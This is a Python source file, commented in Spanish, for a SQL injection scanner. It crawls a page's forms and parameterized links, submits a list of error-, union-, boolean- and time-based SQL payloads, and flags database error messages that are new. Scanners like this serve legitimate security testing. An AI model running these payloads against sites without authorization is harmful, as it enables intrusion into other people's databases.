# scanners/sql_injection_scanner.py
import requests
from bs4 import BeautifulSoup
from urllib.parse import parse_qsl, urlencode, urljoin, urlparse, urlunparse
import re
import time
from typing import List, Dict, Optional
import random

class SQLInjectionScanner:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        })
        
        # Payloads de SQL Injection para diferentes tipos de bases de datos
        self.sql_payloads = [
            # Payloads básicos de error
            "'",
            "\"",
            "')",
            "';",
            "\")",
            "\";",
            
            # Union-based payloads
            "' UNION SELECT NULL--",
            "' UNION SELECT 1,2,3--",
            "' UNION ALL SELECT NULL,NULL--",
            
            # Boolean-based payloads
            "' OR '1'='1",
            "' OR 1=1--",
            "' OR 'a'='a",
            "\" OR \"1\"=\"1",
            "\" OR 1=1--",
            
            # Time-based payloads
            "'; WAITFOR DELAY '00:00:05'--",
            "' OR SLEEP(5)--",
            "'; SELECT pg_sleep(5)--",
            
            # Numeric injection
            "1 OR 1=1",
            "1' OR '1'='1",
            "1) OR (1=1",
        ]
        
        # Patrones de error de bases de datos comunes
        self.error_patterns = [
            # MySQL
            r"mysql_fetch_array\(\)",
            r"mysql_fetch_assoc\(\)",
            r"mysql_num_rows\(\)",
            r"MySQL server version",
            r"supplied argument is not a valid MySQL",
            r"You have an error in your SQL syntax",
            
            # PostgreSQL
            r"pg_query\(\)",
            r"pg_exec\(\)",
            r"PostgreSQL query failed",
            r"invalid input syntax for",
            
            # SQL Server
            r"Microsoft OLE DB Provider for SQL Server",
            r"Unclosed quotation mark after the character string",
            r"Microsoft JET Database Engine",
            
            # Oracle
            r"ORA-[0-9]{4,5}",
            r"Oracle ODBC",
            r"Oracle Driver",
            
            # SQLite
            r"SQLite/JDBCDriver",
            r"System\.Data\.SQLite\.SQLiteException",
            
            # Errores generales
            r"SQL syntax.*MySQL",
            r"Warning.*mysql_.*",
            r"valid MySQL result",
            r"MySqlClient\.",
            r"Syntax error.*query expression",
        ]
    
    def scan_url(self, target_url: str) -> Dict:
        """
        Escanea una URL buscando vulnerabilidades de SQL Injection
        """
        print(f"💉 Iniciando escaneo SQL Injection para: {target_url}")
        
        results = {
            "url": target_url,
            "vulnerable": False,
            "vulnerabilities": [],
            "forms_found": 0,
            "params_tested": 0,
            "scan_time": None,
            "error": None
        }
        
        start_time = time.time()
        
        try:
            # 1. Obtener la página principal
            response = self.session.get(target_url, timeout=15, allow_redirects=False)
            if response.status_code != 200:
                results["error"] = f"No se pudo acceder a la URL. Código: {response.status_code}"
                return results
            
            soup = BeautifulSoup(response.text, 'html.parser')
            
            # 2. Buscar formularios en la página
            forms = soup.find_all('form')
            results["forms_found"] = len(forms)
            
            print(f"📋 Formularios encontrados: {len(forms)}")
            
            # 3. Probar SQL injection en formularios
            for form in forms:
                vuln_found, tested = self._test_form_sqli(target_url, form)
                results["params_tested"] += tested
                if vuln_found:
                    results["vulnerabilities"].extend(vuln_found)
                    results["vulnerable"] = True
            
            # Probar únicamente parámetros que existen en el objetivo o en
            # enlaces descubiertos. Inventar nombres comunes genera ruido.
            param_urls = self._extract_urls_with_params(target_url, soup)
            if urlparse(target_url).query:
                param_urls.insert(0, target_url)
            param_urls = list(dict.fromkeys(param_urls))[:5]
            for param_url in param_urls:
                url_vuln, tested = self._test_url_sqli(param_url)
                results["params_tested"] += tested
                if url_vuln:
                    results["vulnerabilities"].extend(url_vuln)
                    results["vulnerable"] = True
                    
        except requests.RequestException as e:
            results["error"] = f"Error de conexión: {str(e)}"
        except Exception as e:
            results["error"] = f"Error inesperado: {str(e)}"
        
        results["scan_time"] = round(time.time() - start_time, 2)
        
        # Mostrar resultados
        if results["vulnerable"]:
            print(f"🚨 ¡VULNERABILIDAD SQL INJECTION ENCONTRADA!")
            print(f"   Vulnerabilidades: {len(results['vulnerabilities'])}")
            for vuln in results["vulnerabilities"]:
                print(f"   - {vuln['type']} en {vuln['location']}")
        else:
            print(f"✅ No se encontraron vulnerabilidades SQL Injection")
        
        print(f"⏱️  Tiempo de escaneo: {results['scan_time']} segundos")
        
        return results
    
    @staticmethod
    def _build_form_data(form) -> tuple[dict[str, str], list[str]]:
        """Build the successful controls a browser would submit."""
        form_data: dict[str, str] = {}
        testable_fields: list[str] = []
        submitter_added = False

        for field in form.find_all(["input", "textarea", "select", "button"]):
            name = field.get("name")
            if not name or field.has_attr("disabled"):
                continue

            tag_name = field.name.lower()
            default_type = "submit" if tag_name == "button" else "text"
            field_type = field.get("type", default_type).lower()

            if field_type == "hidden":
                form_data[name] = field.get("value", "")
                continue
            if field_type == "submit":
                if not submitter_added:
                    form_data[name] = (
                        field.get("value") or field.get_text(strip=True) or "Submit"
                    )
                    submitter_added = True
                continue
            if field_type in {"button", "file", "reset", "image"}:
                continue
            if field_type in {"checkbox", "radio"}:
                if field.has_attr("checked"):
                    form_data[name] = field.get("value", "on")
                continue

            if tag_name == "select":
                option = field.find("option", selected=True) or field.find("option")
                value = "" if option is None else option.get("value", option.get_text())
            elif tag_name == "textarea":
                value = field.get_text() or "test"
            else:
                value = field.get("value") or "test"

            form_data[name] = value
            if not re.search(r"(csrf|xsrf|token|nonce)", name, re.I):
                testable_fields.append(name)

        return form_data, testable_fields

    def _test_form_sqli(self, base_url: str, form) -> tuple[List[Dict], int]:
        """
        Prueba SQL injection en un formulario específico
        """
        vulnerabilities = []
        tested_fields = 0
        
        try:
            # Obtener información del formulario
            action = form.get('action', '')
            method = form.get('method', 'get').lower()
            
            # Construir URL completa
            form_url = urljoin(base_url, action)
            form_origin = urlparse(form_url)
            base_origin = urlparse(base_url)
            if (form_origin.scheme, form_origin.netloc) != (
                base_origin.scheme,
                base_origin.netloc,
            ):
                return vulnerabilities, tested_fields
            if method not in {'get', 'post'}:
                return vulnerabilities, tested_fields
            
            # Obtener todos los campos del formulario
            form_data, testable_fields = self._build_form_data(form)
            
            if not form_data:
                return vulnerabilities, tested_fields
            
            print(f"💉 Probando SQL injection en formulario: {form_url}")
            print(f"   Campos: {list(form_data.keys())}")
            
            # Obtener respuesta normal primero (baseline)
            try:
                if method == 'post':
                    normal_response = self.session.post(
                        form_url, data=form_data, timeout=15, allow_redirects=False
                    )
                else:
                    normal_response = self.session.get(
                        form_url, params=form_data, timeout=15, allow_redirects=False
                    )
                normal_content = normal_response.text
                normal_length = len(normal_content)
            except requests.RequestException:
                return vulnerabilities, tested_fields
            
            # Probar cada payload en cada campo susceptible
            for field_name in testable_fields:
                if self._is_injectable_field(field_name, form_data[field_name]):
                    tested_fields += 1
                    for payload in self.sql_payloads:
                        test_data = form_data.copy()
                        test_data[field_name] = payload
                        
                        try:
                            if method == 'post':
                                response = self.session.post(
                                    form_url, data=test_data, timeout=15, allow_redirects=False
                                )
                            else:
                                response = self.session.get(
                                    form_url, params=test_data, timeout=15, allow_redirects=False
                                )
                            
                            # Verificar diferentes tipos de SQL injection
                            vuln_found = self._analyze_response_for_sqli(
                                response, normal_response, payload, {
                                    "type": "Form SQL Injection",
                                    "location": form_url,
                                    "field": field_name,
                                    "method": method.upper()
                                }
                            )
                            
                            if vuln_found:
                                vulnerabilities.append(vuln_found)
                                print(f"🚨 SQL Injection encontrado en campo '{field_name}'!")
                                break  # No probar más payloads en este campo
                        
                        except requests.RequestException:
                            continue
                        
                        # Pausa para no saturar
                        time.sleep(0.2)
        
        except Exception as e:
            print(f"❌ Error probando formulario SQL injection: {e}")
        
        return vulnerabilities, tested_fields
    
    def _test_url_sqli(self, url: str) -> tuple[List[Dict], int]:
        """
        Prueba SQL injection en una URL que ya tiene parámetros
        """
        vulnerabilities = []
        tested_params = 0
        
        try:
            parsed_url = urlparse(url)
            if not parsed_url.query:
                return vulnerabilities, tested_params
            
            # Obtener respuesta normal
            normal_response = self.session.get(url, timeout=15, allow_redirects=False)
            
            params = parse_qsl(parsed_url.query, keep_blank_values=True)
            for index, (param_name, _param_value) in enumerate(params):
                tested_params += 1
                for payload in self.sql_payloads[:5]:
                    try:
                        modified = list(params)
                        modified[index] = (param_name, payload)
                        test_url = urlunparse(parsed_url._replace(query=urlencode(modified)))

                        response = self.session.get(
                            test_url, timeout=15, allow_redirects=False
                        )

                        vuln_found = self._analyze_response_for_sqli(
                            response, normal_response, payload, {
                                "type": "URL SQL Injection",
                                "location": test_url,
                                "parameter": param_name,
                                "method": "GET"
                            }
                        )

                        if vuln_found:
                            vulnerabilities.append(vuln_found)
                            break

                    except requests.RequestException:
                        continue

                    time.sleep(0.1)
        
        except Exception as e:
            print(f"❌ Error probando URL SQL injection: {e}")
        
        return vulnerabilities, tested_params
    
    def _analyze_response_for_sqli(self, response, normal_response, payload, base_info) -> Optional[Dict]:
        """
        Analiza la respuesta para detectar SQL injection
        """
        response_text = response.text
        normal_text = normal_response.text
        
        # Solo un error específico de base de datos NUEVO es evidencia suficiente.
        # Cambios de tamaño o códigos 400/500 aparecen también por validación,
        # WAF, contenido dinámico y rate limiting; por sí solos no confirman SQLi.
        for pattern in self.error_patterns:
            attack_match = re.search(pattern, response_text, re.IGNORECASE)
            baseline_match = re.search(pattern, normal_text, re.IGNORECASE)
            if attack_match and not baseline_match:
                return {
                    **base_info,
                    "payload": payload,
                    "severity": "HIGH",
                    "confidence": "high",
                    "evidence": f"Error de base de datos nuevo: {attack_match.group(0)[:160]}",
                    "description": "La entrada provocó un error específico del motor SQL ausente en la respuesta base.",
                    "recommendation": "Usar consultas parametrizadas y no mostrar errores del motor de base de datos.",
                    "details": f"Patrón confirmado: {pattern}",
                }
        return None
    
    def _is_injectable_field(self, field_name: str, field_value: str) -> bool:
        """
        Determina si un campo es susceptible a SQL injection
        """
        # Campos que típicamente son vulnerables
        injectable_fields = [
            'id', 'user_id', 'product_id', 'category_id',
            'search', 'query', 'q', 'keyword',
            'username', 'email', 'login',
            'sort', 'order', 'filter'
        ]
        
        # Si el nombre del campo sugiere que podría ser vulnerable
        field_lower = field_name.lower()
        for injectable in injectable_fields:
            if injectable in field_lower:
                return True
        
        # Si el valor del campo parece numérico
        if field_value.isdigit():
            return True
        
        return True  # Por defecto, probar todos los campos
    
    def _extract_urls_with_params(self, base_url: str, soup) -> List[str]:
        """
        Extrae URLs con parámetros de la página
        """
        urls = []
        links = soup.find_all('a', href=True)
        
        for link in links:
            href = link['href']
            full_url = urljoin(base_url, href)

            full_origin = urlparse(full_url)
            base_origin = urlparse(base_url)
            if (full_origin.scheme, full_origin.netloc) != (
                base_origin.scheme,
                base_origin.netloc,
            ):
                continue
            if urlparse(full_url).query:
                urls.append(full_url)
        
        return urls[:5]  # Limitar a 5 URLs para no ser demasiado lento

# Función de prueba
def test_sql_scanner():
    scanner = SQLInjectionScanner()
    
    test_urls = [
        "http://testphp.vulnweb.com/artists.php?artist=1",
        "http://testphp.vulnweb.com/listproducts.php?cat=1",
        "http://testphp.vulnweb.com/",
    ]
    
    for url in test_urls:
        print(f"\n{'='*60}")
        print(f"PROBANDO SQL INJECTION: {url}")
        print(f"{'='*60}")
        
        result = scanner.scan_url(url)
        
        if result["error"]:
            print(f"❌ Error: {result['error']}")
        else:
            print(f"📊 RESUMEN:")
            print(f"   - Formularios encontrados: {result['forms_found']}")
            print(f"   - Vulnerable: {'SÍ' if result['vulnerable'] else 'NO'}")
            print(f"   - Vulnerabilidades: {len(result['vulnerabilities'])}")
            print(f"   - Tiempo: {result['scan_time']}s")
            
            if result["vulnerabilities"]:
                print(f"\n💉 DETALLES DE VULNERABILIDADES:")
                for i, vuln in enumerate(result["vulnerabilities"], 1):
                    print(f"   {i}. {vuln['type']}")
                    print(f"      Ubicación: {vuln['location']}")
                    print(f"      Payload: {vuln['payload']}")
                    print(f"      Severidad: {vuln['severity']}")
                    print(f"      Evidencia: {vuln['evidence']}")

if __name__ == "__main__":
    test_sql_scanner()
